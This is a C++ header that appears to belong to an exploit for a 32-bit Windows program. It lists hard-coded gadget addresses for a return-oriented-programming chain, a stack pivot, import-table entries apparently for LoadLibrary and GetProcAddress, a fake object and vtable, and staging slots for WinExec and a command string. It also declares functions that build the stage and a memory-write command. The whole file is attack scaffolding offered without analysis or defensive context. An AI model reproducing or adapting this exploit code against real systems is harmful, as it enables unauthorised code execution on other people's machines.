#pragma once

#include <cstdint>
#include <string>
#include <vector>

static const uint32_t G_POP_ECX = 0x40296e;
static const uint32_t G_DEREF   = 0x401bc6;
static const uint32_t G_JMP_EAX = 0x415a4c;
static const uint32_t G_STORE   = 0x409e81;
static const uint32_t PIVOT     = 0x43a7e5;
static const uint32_t G_EXIT    = 0x456938;

static const uint32_t IAT_LL    = 0x4be03c;
static const uint32_t IAT_GPA   = 0x4be038;

static const uint32_t PAY_BASE  = 0x9d42da;
static const uint32_t FAKE_OBJ  = 0x9d5000;
static const uint32_t VT        = 0x9d6000;
static const uint32_t P_K32      = 0x9d6300;
static const uint32_t P_WINEXEC  = 0x9d6320;
static const uint32_t P_CMD      = 0x9d6400;
static const uint32_t STAGE_END  = 0x9d6900;

static const uint32_t TARGET_PTR = 0x4f07c4;
static const uint32_t STAGE_LAYOUT = 0x2200;
static const uint32_t STAGE_MAX    = 0xFFFC;

std::vector<uint8_t> build_stage();
std::vector<uint8_t> build_cmd2(uint32_t target, uint32_t value, uint8_t flag = 0);
std::vector<uint8_t> build_cmd0();
